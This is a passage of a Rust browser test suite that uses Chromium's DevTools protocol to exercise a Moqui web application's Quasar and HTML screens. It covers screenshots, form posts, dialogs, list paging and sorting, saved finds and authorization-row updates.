                "moqui.webrootVue.$q.dark.set({dark}), document.querySelector('.m-rich-text').scrollIntoView({{block: 'start'}}), true"
            ));
            save(browser, &format!("rich-text-{mode}-{width}.png"));
        }
    }
    browser.call("Emulation.clearDeviceMetricsOverride", serde_json::json!({}));
    browser.eval("moqui.webrootVue.$q.dark.set(false), true");
}

/// The header with the palette open and with the `+` menu open, light and dark, 1280 and 390 px wide, as PNGs in `dir`.
fn shell_shots(browser: &mut Browser, page: &str, dir: &std::path::Path) {
    use base64::Engine as _;
    std::fs::create_dir_all(dir).unwrap();
    let save = |browser: &mut Browser, name: &str| {
        browser.pump(Duration::from_millis(500));
        let shot = browser.call("Page.captureScreenshot", serde_json::json!({"format": "png"}));
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(shot["data"].as_str().unwrap())
            .unwrap();
        std::fs::write(dir.join(name), bytes).unwrap();
    };
    for (width, height) in [(1280, 900), (390, 844)] {
        browser.call(
            "Emulation.setDeviceMetricsOverride",
            serde_json::json!({"width": width, "height": height, "deviceScaleFactor": 1, "mobile": width < 600}),
        );
        browser.navigate(page);
        browser.wait_for(
            "the shell data",
            "!!(window.moqui && moqui.webrootVue && moqui.webrootVue.shellData && moqui.webrootVue.screenRecord)",
            WAIT,
        );
        for dark in [false, true] {
            let mode = if dark { "dark" } else { "light" };
            browser.eval(&format!("moqui.webrootVue.$q.dark.set({dark}), true"));
            ctrl_k(browser);
            browser.wait_for(
                "the palette",
                "document.activeElement && document.activeElement.id === 'm-palette-input'",
                WAIT,
            );
            browser.type_text("gallery");
            palette_row(browser, "the gallery screens", "Gallery");
            browser.wait_for(
                "the palette search",
                "Array.from(document.querySelectorAll('#m-palette .q-item__label--header')).some((el) => el.innerText.indexOf('Enumerations') >= 0) \
                 || !document.querySelector('#m-palette .q-spinner')",
                WAIT,
            );
            save(browser, &format!("palette-{mode}-{width}.png"));
            browser.press("Escape");
            browser.wait_for("the palette closed", "!document.getElementById('m-palette')", WAIT);
            browser.click("the + menu", "document.getElementById('m-quick-create-menu')");
            browser.wait_for("the + menu open", "!!document.querySelector('.q-menu')", WAIT);
            save(browser, &format!("quick-create-{mode}-{width}.png"));
            browser.press("Escape");
            browser.wait_for("the + menu closed", "!document.querySelector('.q-menu')", WAIT);
        }
    }
    browser.call("Emulation.clearDeviceMetricsOverride", serde_json::json!({}));
    // dark mode was set on the page only, not saved as the user's preference
    browser.eval("moqui.webrootVue.$q.dark.set(false), true");
}

/// The user id of a seeded user.
fn user_id_of(gate: &common::Gate, username: &str) -> String {
    use moqui_lib::object::Value;
    let factory = gate.server.factory();
    let ctx = factory.new_context();
    let entered = ctx.enter();
    let authz = ctx.disable_authz();
    let row = factory
        .entity()
        .unwrap()
        .find("moqui.security.UserAccount")
        .unwrap()
        .eq("username", Value::string(username))
        .one()
        .unwrap()
        .unwrap();
    let user_id = row.get("userId").and_then(Value::as_str).unwrap_or("").to_string();
    drop(authz);
    drop(entered);
    user_id
}

/// Send a notification to the user through the core API until the page shows it: the socket's subscription is applied on the
/// service pool after it opens, so the first sends can come before it. Returns the shown text.
fn notify_until_shown(browser: &mut Browser, gate: &common::Gate, user_id: &str, label: &str, shown: &str) -> String {
    let deadline = std::time::Instant::now() + WAIT;
    let mut sent = 0;
    while std::time::Instant::now() < deadline {
        sent += 1;
        let factory = gate.server.factory();
        let ctx = factory.new_context();
        let entered = ctx.enter();
        let authz = ctx.disable_authz();
        let mut note = moqui_core::notify::NotificationMessage::new();
        note.topic("GateNotify")
            .user_id(user_id)
            .title(format!("Gate note {label} {sent}"))
            .link("/qapps/System")
            .notification_type("success")
            .show_alert(true)
            .persist(false)
            .message_json("{\"n\":1}")
            .send()
            .unwrap();
        drop(authz);
        drop(entered);
        let until = std::time::Instant::now() + Duration::from_millis(750);
        while std::time::Instant::now() < until {
            browser.pump(Duration::from_millis(100));
            if let Ok(serde_json::Value::String(text)) = browser.try_eval(shown) {
                return text;
            }
        }
    }
    panic!("the {label} page did not show a notification after {sent} sends");
}

/// The authorization row the qvt tests change: its action from the database.
fn authz_action(gate: &common::Gate) -> String {
    use moqui_lib::object::Value;
    let factory = gate.server.factory();
    let ctx = factory.new_context();
    let entered = ctx.enter();
    let authz = ctx.disable_authz();
    let row = factory
        .entity()
        .unwrap()
        .find("moqui.security.ArtifactAuthz")
        .unwrap()
        .eq("artifactAuthzId", Value::string("SYSTEM_APP_ALL"))
        .one()
        .unwrap()
        .unwrap();
    let action = row
        .get("authzActionEnumId")
        .and_then(Value::as_str)
        .unwrap_or("")
        .to_string();
    drop(authz);
    drop(entered);
    action
}

/// The fixture through the `/qapps` shell (server-merged, or server-static when the gate marks it): the shell mounts, the screen renders, a
/// Quasar menu chooses a value, a dialog opens and closes, and a row's m-form posts with the session token.
fn qapps_fixture(browser: &mut Browser, base: &str, gate: &common::Gate, description: &str, action: (&str, &str)) {
    let (action_id, action_label) = action;
    let page = format!("{base}/qapps{FIXTURE}?artifactGroupId=SYSTEM_APP");
    browser.navigate(&page);
    browser.wait_for(
        "the shell mounted",
        "!!(window.moqui && moqui.webrootVue) && document.getElementById('apps-root').style.display !== 'none'",
        WAIT,
    );
    browser.wait_for(
        "the form-single shows its value",
        &format!("Array.from(document.querySelectorAll('input')).some((el) => el.value === {description:?})"),
        WAIT,
    );
    browser.wait_for(
        "the rows of the authorizations",
        "document.body.innerText.indexOf('SYSTEM_APP_ADMIN') >= 0",
        WAIT,
    );
    browser.eval(FETCH_SPY);
    // a single m-drop-down shows the selected option's label in the page (hide-selected is only for multiple)
    let text = browser.eval(
        "document.body.innerText + '\\n' + Array.from(document.querySelectorAll('input')).map((el) => el.value).join('\\n')",
    );
    let text = text.as_str().unwrap();
    for wanted in [
        "Artifact Group Detail",
        "SYSTEM_APP_ALL",
        "Administrators (full access) -",
        "Always Allow (overrides Deny)",
        "component://tools/screen/System.xml",
    ] {
        assert!(text.contains(wanted), "{wanted} in {text}");
    }
    for literal in ["{{", "${", "ec."] {
        assert!(!text.contains(literal), "{literal} in {text}");
    }
    // the m-form is a QForm, and Chart.js and Mermaid are not loaded on a page that does not use them
    assert_eq!(
        browser.eval("document.getElementById('ArtifactGroupForm').classList.contains('q-form')"),
        true
    );
    assert_eq!(
        browser.eval("typeof window.Chart + typeof window.mermaid"),
        "undefinedundefined"
    );

    // a dialog: its button opens a QDialog with a drop-down whose options the server gave
    browser.click("the add authorization button", &by_text("button", "Add Authorization"));
    browser.wait_for(
        "the dialog",
        "Array.from(document.querySelectorAll('.q-dialog')).some((el) => el.innerText.indexOf('User Group') >= 0)",
        WAIT,
    );
    browser.click(
        "the user group drop-down",
        "document.querySelector('.q-dialog [id=\"CreateArtifactAuthz_userGroupId\"]')",
    );
    browser.wait_for(
        "the options of the user group",
        "Array.from(document.querySelectorAll('.q-menu .q-item')).some((el) => el.innerText.indexOf('Administrators (full access)') >= 0)",
        WAIT,
    );
    // Escape closes the menu, and the close button of the dialog the dialog
    browser.press("Escape");
    browser.wait_for(
        "the menu closed",
        "document.querySelectorAll('.q-menu').length === 0",
        WAIT,
    );
    if browser.eval("document.querySelectorAll('.q-dialog').length > 0") == true {
        browser.click("the close button of the dialog", &by_text(".q-dialog button", "close"));
    }
    browser.wait_for(
        "the dialog closed",
        "document.querySelectorAll('.q-dialog').length === 0",
        WAIT,
    );

    // a row of the list: choose another action in its Quasar menu and post the row
    browser.click(
        "the action of the second authorization",
        "document.getElementById('ArtifactAuthzList_authzActionEnumId_1')",
    );
    browser.click(
        "the new action",
        &format!("Array.from(document.querySelectorAll('.q-menu .q-item')).find((el) => el.innerText.trim() === {action_label:?})"),
    );
    browser.wait_for(
        "the menu closed",
        "document.querySelectorAll('.q-menu').length === 0",
        WAIT,
    );
    browser.click(
        "the update button of the row",
        "Array.from(document.querySelectorAll('[id=\"ArtifactAuthzList_1\"] button')).find((el) => el.innerText.trim() === 'Update')",
    );
    let posted = fetched(browser, "the post of the row", "/updateArtifactAuthz");
    assert_eq!(posted["method"], "POST", "{posted}");
    assert_eq!(posted["status"], 200, "{posted}");
    browser.wait_for("the row was stored", "window.__gate.fetches.length > 0", WAIT);
    let deadline = std::time::Instant::now() + WAIT;
    while authz_action(gate) != action_id {
        assert!(
            std::time::Instant::now() < deadline,
            "the row post did not store {action_id}"
        );
        std::thread::sleep(Duration::from_millis(100));
    }
    browser.pump(Duration::from_millis(500));
    assert_clean(browser, &page);
}

/// Server-merged qvt widgets in the shell: Chart.js and Mermaid load on first use, click to edit is a QPopupEdit, a date comes from
/// a QDate popup, the drop-down from a QMenu, the form posts in the background, the column dialog opens, and the list pages.
fn qapps_widgets(browser: &mut Browser, base: &str) {
    let page = format!("{base}/qapps/GateWidgets");
    browser.navigate(&page);
    browser.wait_for(
        "the screen",
        "document.body.innerText.indexOf('Gate widgets') >= 0",
        WAIT,
    );
    browser.eval(FETCH_SPY);
    // a box with initial="closed" starts closed (its Boolean prop is bound, not the text "false") and opens from its title
    assert_eq!(
        browser.eval("(() => { const text = Array.from(document.querySelectorAll('p')).find((el) => el.textContent === 'Shown once opened'); return !!text && text.offsetParent === null; })()"),
        true
    );
    browser.click(
        "the closed box's title",
        &by_text(".m-container-box .text-subtitle1", "Gate closed box"),
    );
    browser.wait_for(
        "the box opened",
        "Array.from(document.querySelectorAll('p')).some((el) => el.textContent === 'Shown once opened' && el.offsetParent !== null)",
        WAIT,
    );
    browser.wait_for(
        "Chart.js drew the chart",
        "!!(window.Chart && Chart.getChart(document.querySelector('#GateCharts canvas')))",
        WAIT,
    );
    browser.wait_for(
        "Mermaid drew the diagram",
        "!!(window.mermaid && document.querySelector('#GateCharts svg') && document.querySelector('#GateCharts svg').textContent.indexOf('GateB') >= 0)",
        WAIT,
    );

    // click to edit
    browser.click("the editable text", "document.getElementById('GateEditable')");
    browser.wait_for(
        "the popup editor",
        "!!document.querySelector('.q-popup-edit input')",
        WAIT,
    );
    browser.eval(
        "(() => { const input = document.querySelector('.q-popup-edit input'); input.value = 'Edited in Quasar';          input.dispatchEvent(new Event('input', {bubbles: true})); return true; })()",
    );
    browser.click("the save button", &by_text(".q-popup-edit button", "Save"));
    let saved = fetched(browser, "the editable post", "/saveValue");
    assert_eq!(saved["status"], 200, "{saved}");
    let body: serde_json::Value = serde_json::from_str(saved["body"].as_str().unwrap()).unwrap();
    assert_eq!(body["saved"], "Edited in Quasar", "{saved}");
    browser.wait_for(
        "the new text",
        "document.getElementById('GateEditable').innerText.trim() === 'Edited in Quasar'",
        WAIT,
    );

    // the note, a date from the QDate popup, and Beta from the drop-down's menu
    browser.click("the note", "document.querySelector('[id=\"NoteForm_note\"]')");
    browser.type_text("hello");
    browser.click(
        "the calendar button of the date",
        "(document.querySelector('[id=\"NoteForm_when\"]') || {closest: () => null}).closest('.q-field').querySelector('.q-icon, button')",
    );
    browser.wait_for("the date popup", "!!document.querySelector('.q-date')", WAIT);
    browser.click("day 15", &by_text(".q-date__calendar-item button", "15"));
    browser.wait_for(
        "the date",
        "/^\\d{4}-\\d\\d-15$/.test(document.querySelector('[id=\"NoteForm_when\"]').value)",
        WAIT,
    );
    browser.press("Escape");
    browser.click("the kind drop-down", "document.querySelector('[id=\"NoteForm_kind\"]')");
    // Beta scrolled into view and still there on the next look: the menu follows a page scroll a moment later, and the click
    // lands where the option was measured
    browser.wait_for(
        "Beta in place",
        "(() => { const el = Array.from(document.querySelectorAll('.q-menu .q-item')).find((el) => el.innerText.trim() === 'Beta'); \
         if (!el) return false; el.scrollIntoView({block: 'center'}); const at = JSON.stringify(el.getBoundingClientRect()); \
         const same = window.gateBetaAt === at; window.gateBetaAt = at; return same; })()",
        WAIT,
    );
    browser.click(
        "Beta",
        "Array.from(document.querySelectorAll('.q-menu .q-item')).find((el) => el.innerText.trim() === 'Beta')",
    );
    browser.wait_for(
        "the menu closed",
        "document.querySelectorAll('.q-menu').length === 0",
        WAIT,
    );
    browser.click("the send button", &by_text("button", "Send"));
    let sent = fetched(browser, "the form post", "/saveNote");
    assert_eq!(sent["status"], 200, "{sent}");
    let body: serde_json::Value = serde_json::from_str(sent["body"].as_str().unwrap()).unwrap();
    assert_eq!(body["note"], "hello", "{sent}");
    assert_eq!(body["kind"], "B", "{sent}");
    assert!(body["when"].as_str().unwrap().ends_with("-15"), "{sent}");
    browser.wait_for(
        "the message of the form",
        "document.body.innerText.indexOf('Note sent') >= 0",
        WAIT,
    );

    // a validation error from the transition is drawn on its Quasar field
    browser.click("the code", "document.querySelector('[id=\"CodeForm_code\"]')");
    browser.type_text("abc");
    field_error_by_its_field(
        browser,
        &by_text("button", "Check"),
        "Array.from(document.querySelectorAll('.q-field--error')).some((el) => el.innerText.indexOf('Code needs a digit') >= 0)",
        "Array.from(document.querySelectorAll('.q-notification')).some((el) => el.innerText.indexOf('Code needs a digit') >= 0)",
    );
    browser.type_text("1");
    browser.wait_for(
        "the error cleared by a new value",
        "document.querySelectorAll('.q-field--error').length === 0",
        WAIT,
    );

    // the column dialog
    browser.click("the columns button", &by_text("button", "view_column\nColumns"));
    browser.wait_for(
        "the column dialog",
        "Array.from(document.querySelectorAll('.q-dialog')).some((el) => el.innerText.indexOf('Enum ID') >= 0)",
        WAIT,
    );
    browser.press("Escape");
    browser.wait_for(
        "the dialog closed",
        "document.querySelectorAll('.q-dialog').length === 0",
        WAIT,
    );

    // the pages of the list
    browser.click("page 2", &by_text(".q-pagination button", "2"));
    browser.wait_for("page 2", "/\\b21-40 \\/ \\d+/.test(document.body.innerText)", WAIT);
    browser.pump(Duration::from_millis(500));
    assert_clean(browser, &page);
}

/// A background submit whose transition leaves a validation error for `code`: the error shows by the field (`shown` finds it) and is
/// not also a toast (`toast` finds one). The 400 of the answer (a refusal, MD5-5) is the only problem on the console.
fn field_error_by_its_field(browser: &mut Browser, submit: &str, shown: &str, toast: &str) {
    browser.click("the check button", submit);
    let answer = fetched(browser, "the check post", "/checkCode");
    assert_eq!(answer["status"], 400, "{answer}");
    let body: serde_json::Value = serde_json::from_str(answer["body"].as_str().unwrap()).unwrap();
    assert_eq!(body["validationErrors"][0]["field"], "code", "{answer}");
    assert_eq!(body["validationErrors"][0]["fieldPretty"], "Code", "{answer}");
    browser.wait_for("the error by the field", shown, WAIT);
    browser.pump(Duration::from_millis(300));
    assert_eq!(
        browser.eval(toast),
        serde_json::Value::Bool(false),
        "the field error is not also a toast"
    );
    let problems = browser.take_problems();
    assert!(
        problems.iter().all(|problem| format!("{problem:?}").contains("400")),
        "only the 400 of the answer: {problems:#?}"
    );
}

/// The server-static fixture: the template is a script that registers a render function, and the data comes from `/actions`.
fn static_fixture(browser: &mut Browser, base: &str) {
    let page = format!("{base}/qapps{FIXTURE}?artifactGroupId=SYSTEM_APP");
    browser.navigate(&page);
    browser.wait_for(
        "the form-single shows its value from /actions",
        "Array.from(document.querySelectorAll('input')).some((el) => el.value === 'System App (via root screen)')",
        WAIT,
    );
    browser.wait_for(
        "the rows from /actions/ArtifactAuthzList",
        "document.body.innerText.indexOf('SYSTEM_APP_ADMIN') >= 0",
        WAIT,
    );
    let path = format!("/apps{FIXTURE}");
    assert_eq!(
        browser.eval(&format!("typeof (moqui.qvtStatic || {{}})[{path:?}]")),
        "function"
    );
    let resources = browser.eval("performance.getEntriesByType('resource').map((entry) => entry.name)");
    let resources: Vec<&str> = resources
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|name| name.as_str())
        .collect();
    assert!(
        resources.iter().any(|name| name.contains(&format!("{path}.qvt"))),
        "{resources:?}"
    );
    assert!(
        resources.iter().any(|name| name.contains(&format!("{path}/actions?"))),
        "{resources:?}"
    );
    assert!(
        resources
            .iter()
            .any(|name| name.contains(&format!("{path}/actions/ArtifactAuthzList"))),
        "{resources:?}"
    );
    assert_clean(browser, &page);
}

/// A server-static list: its pages and sort fetch `/actions/EnumList` and redraw.
fn static_list(browser: &mut Browser, base: &str) {
    let page = format!("{base}/qapps/GateStaticList");
    browser.navigate(&page);
    browser.wait_for("the list", "/1-20 \\/ \\d+/.test(document.body.innerText)", WAIT);
    assert_eq!(
        browser.eval("typeof (moqui.qvtStatic || {})['/apps/GateStaticList']"),
        "function"
    );
    // every component runs its precompiled render function: none is left with a string template for the browser to compile
    assert_eq!(
        browser.eval("Object.keys(moqui.qvt.components).filter((name) => typeof moqui.qvt.components[name].template === 'string').join(',')"),
        ""
    );
    let text = browser.eval("document.body.innerText");
    let text = text.as_str().unwrap();
    assert!(text.contains("Enumerations of john.doe"), "{text}");
    for literal in ["{{", "${", "ec."] {
        assert!(!text.contains(literal), "{literal} in {text}");
    }
    browser.eval(FETCH_SPY);
    // the first cell of a row is its row-selection checkbox; the enum id is the second
    let first_row =
        "document.querySelectorAll('#EnumList_table .tbody .tr')[0].querySelectorAll('.td')[1].innerText.trim()";
    let first = browser.eval(first_row);
    browser.click("page 2", &by_text(".q-pagination button", "2"));
    browser.wait_for("page 2", "/\\b21-40 \\/ \\d+/.test(document.body.innerText)", WAIT);
    let rows = fetched(browser, "the rows of page 2", "/actions/EnumList");
    assert!(rows["url"].as_str().unwrap().contains("pageIndex=1"), "{rows}");
    assert_ne!(browser.eval(first_row), first);
    // descending by the enum id: the first row is the last id
    browser.click(
        "the descending sort of the enum id",
        "document.querySelectorAll('#EnumList_table .thead .form-order-by a')[1]",
    );
    browser.wait_for(
        "sorted, back on the first page",
        "/1-20 \\/ \\d+/.test(document.body.innerText) && window.__gate.fetches.some((f) => f.url.indexOf('orderByField=-enumId') >= 0)",
        WAIT,
    );
    let ids = browser.eval("Array.from(document.querySelectorAll('#EnumList_table .tbody .tr')).map((tr) => tr.querySelectorAll('.td')[1].innerText.trim())");
    let ids: Vec<String> = ids
        .as_array()
        .unwrap()
        .iter()
        .map(|id| id.as_str().unwrap().to_string())
        .collect();
    // the database collation orders, so the check is the ends of the page, not a byte order
    assert_eq!(ids.len(), 20, "{ids:?}");
    // a C collation (initdb with no LANG) is byte order, where lowercase sorts after uppercase
    let after = |a: &str, b: &str| a > b || a.to_lowercase() > b.to_lowercase();
    assert!(after(&ids[0], &ids[19]), "{ids:?}");
    assert!(after(&ids[0], first.as_str().unwrap()), "{ids:?}");

    // the csv export, an item of the Export menu, goes to the screen in csv with the current sort
    browser.click(
        "the Export menu",
        "Array.from(document.querySelectorAll('.q-btn-dropdown')).find((el) => el.innerText.toLowerCase().indexOf('export') >= 0)",
    );
    let csv = browser.wait_for(
        "the csv export item",
        "(Array.from(document.querySelectorAll('.q-menu a')).find((a) => a.href.indexOf('renderMode=csv') >= 0) || {}).href",
        WAIT,
    );
    let csv = csv.as_str().unwrap();
    assert!(
        csv.contains("/apps/GateStaticList?") && csv.contains("orderByField=-enumId"),
        "{csv}"
    );
    browser.press("Escape");
    browser.wait_for(
        "the menu closed",
        "document.querySelectorAll('.q-menu').length === 0",
        WAIT,
    );

    // the find dialog: the header field and the order by
    browser.click("Find Options", &by_text(".q-btn", "Find Options"));
    browser.wait_for(
        "the find dialog",
        "Array.from(document.querySelectorAll('.q-dialog')).some((el) => el.innerText.indexOf('Clear Parameters') >= 0 && el.innerText.indexOf('Order By') >= 0)",
        WAIT,
    );
    browser.press("Escape");
    browser.wait_for(
        "the dialog closed",
        "document.querySelectorAll('.q-dialog').length === 0",
        WAIT,
    );

    // the saved finds dialog: a new saved find of the current sort
    browser.click("Saved Finds", &by_text(".q-btn", "Saved Finds"));
    browser.wait_for(
        "the saved finds dialog",
        "Array.from(document.querySelectorAll('.q-dialog')).some((el) => el.innerText.indexOf('Save New Find') >= 0)",
        WAIT,
    );
    browser.click(
        "the find description",
        "document.querySelector('#EnumList_NewFind_description')",
    );
    browser.type_text("Gate find");
    browser.click("Save New Find", &by_text(".q-dialog .q-btn", "Save New Find"));
    fetched(browser, "the saved find post", "/formSaveFind");
    browser.wait_for(
        "the saved find in the next form request",
        "window.__gate.fetches.some((f) => f.url.indexOf('/actions/EnumList') >= 0 && f.url.indexOf('formListFindId=') >= 0)",
        WAIT,
    );
    browser.press("Escape");
    browser.wait_for(
        "the dialog closed",
        "document.querySelectorAll('.q-dialog').length === 0",
        WAIT,
    );
    browser.click("Saved Finds", &by_text(".q-btn", "Saved Finds"));
    browser.wait_for(
        "the saved find listed",
        "Array.from(document.querySelectorAll('.q-dialog')).some((el) => el.innerText.indexOf('Gate find') >= 0)",
        WAIT,
    );
    browser.press("Escape");
    browser.wait_for(
        "the dialog closed",
        "document.querySelectorAll('.q-dialog').length === 0",
        WAIT,
    );

    // row selection: check the first row, open the row actions, and the action posts the selected id as enumId_0
    let picked = browser
        .eval("document.querySelectorAll('#EnumList_table .tbody .tr')[0].querySelectorAll('.td')[1].innerText.trim()");
    browser.click(
        "the first row's checkbox",
        "document.querySelector('#EnumList_table .tbody .q-checkbox')",
    );
    browser.click(
        "the row actions",
        "document.querySelector('#EnumList_table .thead .q-btn')",
    );
    browser.click("Pick", &by_text(".q-menu .q-btn", "Pick"));
    browser.click("Pick Them", &by_text(".q-dialog .q-btn", "Pick Them"));
    let post = fetched(browser, "the row action post", "/pickEnums");
    let sent: Vec<String> = post["sent"]
        .as_array()
        .unwrap()
        .iter()
        .map(|item| item.as_str().unwrap().to_string())
        .collect();
    assert!(
        sent.contains(&format!("enumId_0={}", picked.as_str().unwrap())) && sent.contains(&"_isMulti=true".to_string()),
        "{sent:?}"
    );
    browser.press("Escape");
    browser.wait_for(
        "the dialog closed",
        "document.querySelectorAll('.q-dialog').length === 0",
        WAIT,
    );
    browser.press("Escape");
    browser.wait_for(
        "the menu closed",
        "document.querySelectorAll('.q-menu').length === 0",
        WAIT,
    );

    // the column picker: the dialog lists the columns, and Reset to Default posts and reloads the list
    browser.click("Columns", &by_text(".q-btn", "Columns"));
    browser.wait_for(
        "the column dialog",
        "Array.from(document.querySelectorAll('.q-dialog')).some((el) => el.innerText.indexOf('Do Not Display') >= 0 && el.innerText.indexOf('Enum ID') >= 0)",
        WAIT,
    );
    let before = browser.eval("window.__gate.fetches.filter((f) => f.url.indexOf('/actions/EnumList') >= 0).length");
    browser.click("Reset to Default", &by_text(".q-dialog .q-btn", "Reset to Default"));
    fetched(browser, "the column reset post", "/formSelectColumns");
    browser.wait_for(
        "the list fetched again",
        &format!("window.__gate.fetches.filter((f) => f.url.indexOf('/actions/EnumList') >= 0).length > {before}"),
        WAIT,
    );
    browser.press("Escape");
    browser.wait_for(
        "the dialog closed",
        "document.querySelectorAll('.q-dialog').length === 0",
        WAIT,
    );

    // the board view over the rows the list fetched: a column per type, a card per row (its card slot over the row's scope), and
    // the list's nav row above it; back to the list, the rows are there again
    browser.click(
        "Board",
        "document.querySelector('#EnumList_views .m-list-views-toggle [data-view=board]')",
    );
    browser.wait_for(
        "the board of the page's rows",
        "document.querySelectorAll('#EnumList_views .m-board-card').length === 20 && document.querySelectorAll('#EnumList_views .m-board-col').length > 0 \
         && document.querySelector('#EnumList_table .tbody').offsetParent === null",
        WAIT,
    );
    let card = browser.eval("document.querySelector('#EnumList_views .m-board-card').innerText");
    assert!(card.as_str().unwrap().contains("Description"), "{card}");
    browser.click(
        "List",
        "document.querySelector('#EnumList_views .m-list-views-toggle [data-view=list]')",
    );
    browser.wait_for(
        "the list again",
        "document.querySelector('#EnumList_table .tbody').offsetParent !== null && document.querySelectorAll('#EnumList_table .tbody .tr').length === 20",
        WAIT,
    );
    assert_clean(browser, &page);
}

/// The fixture as `html`: the client is bound, the dialogs open and close, and the form posts through its transition.
fn html_fixture(browser: &mut Browser, base: &str) {
    // under /apps, so the page has the shell: the navbar the screen's menus move into
    let page = format!("{base}/apps{FIXTURE}.html?artifactGroupId=SYSTEM_APP");
    browser.navigate(&page);
    browser.wait_for(
        "moqui-html.js bound the page",
        "!!window.moqui && document.documentElement.classList.contains('js')",
        WAIT,
    );
    assert_eq!(
        browser.eval("document.querySelectorAll('script[src*=\"moqui-html.js\"]').length"),
        1
    );
    assert_eq!(
        browser.eval("document.getElementById('ArtifactGroupForm_description').value"),
        "System App (via root screen)"
    );
    let text = browser.eval("document.body.innerText");
    let text = text.as_str().unwrap();
    for wanted in [
        "SYSTEM_APP_ADMIN",
        "Always Allow (overrides Deny)",
        "Administrators (full access) -",
        "component://tools/screen/System.xml",
    ] {
        assert!(text.contains(wanted), "{wanted} in {text}");
    }
    assert_eq!(browser.eval("document.querySelectorAll('table.form-list').length"), 3);
    // menus moved into the navbar
    browser.wait_for(
        "menus in the navbar",
        "document.querySelectorAll('#header-menus > li').length > 0",
        WAIT,
    );
    // a native dialog opens from its button and closes from its close button
    browser.click(
        "the add authorization button",
        "document.querySelector('[data-dialog=\"AddAuthzDialog\"]')",
    );
    browser.wait_for(
        "the dialog is open",
        "document.getElementById('AddAuthzDialog').open",
        WAIT,
    );
    browser.click(
        "the close button",
        "document.querySelector('#AddAuthzDialog [data-close]')",
    );
    browser.wait_for(
        "the dialog is closed",
        "!document.getElementById('AddAuthzDialog').open",
        WAIT,
    );
    assert_clean(browser, &page);

    // the form posts with the token of the page, the transition redirects back, and the page shows the new value
    browser.eval(
        "(() => { document.getElementById('ArtifactGroupForm_description').value = 'Posted from Chromium'; \
         document.getElementById('ArtifactGroupForm').requestSubmit(); return true; })()",
    );
    browser.wait_event("Page.loadEventFired", WAIT);
    browser.wait_for(
        "the page after the post shows the new value",
        "(document.getElementById('ArtifactGroupForm_description') || {}).value === 'Posted from Chromium'",
        WAIT,
    );
    assert_eq!(
        browser.eval("location.pathname + location.search"),
        format!("/apps{FIXTURE}?artifactGroupId=SYSTEM_APP")
    );
    assert_clean(browser, "the fixture after the post");
}

/// Click to edit, a background submit, the column picker with SortableJS loaded on use, and the pages of a form-list, in `html`.
fn html_widgets(browser: &mut Browser, base: &str) {
    let page = format!("{base}/apps/GateWidgets");
    browser.navigate(&page);
    browser.wait_for("the client", "!!window.moqui", WAIT);
    browser.eval(FETCH_SPY);

    // click to edit
    browser.click("the editable text", "document.getElementById('GateEditable')");
    browser.wait_for(
        "the editor",
        "!!document.querySelector('#GateEditable form input')",
        WAIT,
    );
    browser.eval(
        "(() => { const form = document.querySelector('#GateEditable form'); form.querySelector('input').value = 'Edited in Chromium'; \
         form.requestSubmit(); return true; })()",
    );
    let saved = fetched(browser, "the editable post", "/saveValue");
    assert_eq!(saved["status"], 200, "{saved}");
    let body: serde_json::Value = serde_json::from_str(saved["body"].as_str().unwrap()).unwrap();
    assert_eq!(body["saved"], "Edited in Chromium", "{saved}");
    browser.wait_for(
        "the new text",
        "document.getElementById('GateEditable').textContent === 'Edited in Chromium'",
        WAIT,
    );

    // a background submit with a date, a drop-down, a multiple drop-down that Tom Select (loaded on use) runs, and the success message
    browser.wait_for(
        "Tom Select on the multiple drop-down",
        "!!(window.TomSelect && document.querySelector('#NoteForm select[name=\"tags\"]').tomselect)",
        WAIT,
    );
    browser.eval("document.querySelector('#NoteForm select[name=\"tags\"]').tomselect.setValue(['X', 'Y'])");
    browser.eval(
        "(() => { const form = document.getElementById('NoteForm'); form.note.value = 'hello'; form.when.value = '2026-10-13'; \
         const kind = form.kind; if (kind.tomselect) kind.tomselect.setValue('B'); else kind.value = 'B'; return true; })()",
    );
    browser.click("the send button", "document.querySelector('#NoteForm [type=submit]')");
    let sent = fetched(browser, "the background submit", "/saveNote");
    assert_eq!(sent["status"], 200, "{sent}");
    let body: serde_json::Value = serde_json::from_str(sent["body"].as_str().unwrap()).unwrap();
    assert_eq!(body["note"], "hello", "{sent}");
    assert_eq!(body["when"], "2026-10-13", "{sent}");
    assert_eq!(body["kind"], "B", "{sent}");
    assert_eq!(body["tags"], serde_json::json!(["X", "Y"]), "{sent}");
    browser.wait_for(
        "the message of the form",
        "Array.from(document.querySelectorAll('#toasts .alert')).some((el) => el.textContent.indexOf('Note sent') >= 0)",
        WAIT,
    );
    assert_eq!(
        browser.eval("location.pathname"),
        "/apps/GateWidgets",
        "a background submit stays on the page"
    );

    // a validation error from the transition shows by its field, with the markup of the form macros
    browser.eval("(() => { document.getElementById('CodeForm').code.value = 'abc'; return true; })()");
    field_error_by_its_field(
        browser,
        "document.querySelector('#CodeForm [type=submit]')",
        "(() => { const box = document.querySelector('#CodeForm [name=\"code\"]').closest('.field'); return box.hasAttribute('data-invalid') \
         && box.querySelector('.field-error').textContent === 'Code needs a digit'; })()",
        "Array.from(document.querySelectorAll('#toasts .alert')).some((el) => el.textContent.indexOf('Code needs a digit') >= 0)",
    );

    // the column picker: SortableJS is loaded when the dialog's list is bound, and the tree is written to the hidden input
    browser.wait_for("SortableJS loaded on use", "!!window.Sortable", WAIT);
    browser.click(
        "the columns button",
        "document.querySelector('[data-dialog=\"EnumList_SelColsDialog\"]')",
    );
    browser.wait_for(
        "the columns dialog",
        "document.getElementById('EnumList_SelColsDialog').open",
        WAIT,
    );
    let tree = browser.wait_for(
        "the columns tree",
        "document.getElementById('EnumList_SelColsForm_columnsTree').value",
        WAIT,
    );
    let tree: serde_json::Value = serde_json::from_str(tree.as_str().unwrap()).unwrap();
    assert_eq!(tree[0]["id"], "hidden", "{tree}");
    assert!(
        tree.as_array().unwrap().iter().any(|column| column["children"]
            .as_array()
            .is_some_and(|fields| fields.iter().any(|field| field["id"] == "enumId"))),
        "{tree}"
    );
    browser.click(
        "the close button",
        "document.querySelector('#EnumList_SelColsDialog [data-close]')",
    );
    assert_clean(browser, &page);

    // the pages of the list
    let first = browser.eval("document.querySelector('#EnumList_table tbody tr td').innerText.trim()");
    browser.click("page 2", &by_text("ul.pagination a", "2"));
    browser.wait_event("Page.loadEventFired", WAIT);
    browser.wait_for(
        "page 2",
        "/Page 2 of \\d+ \\(21 - 40 of \\d+\\)/.test(document.body.innerText)",
        WAIT,
    );
    assert_ne!(
        browser.eval("document.querySelector('#EnumList_table tbody tr td').innerText.trim()"),
        first
    );
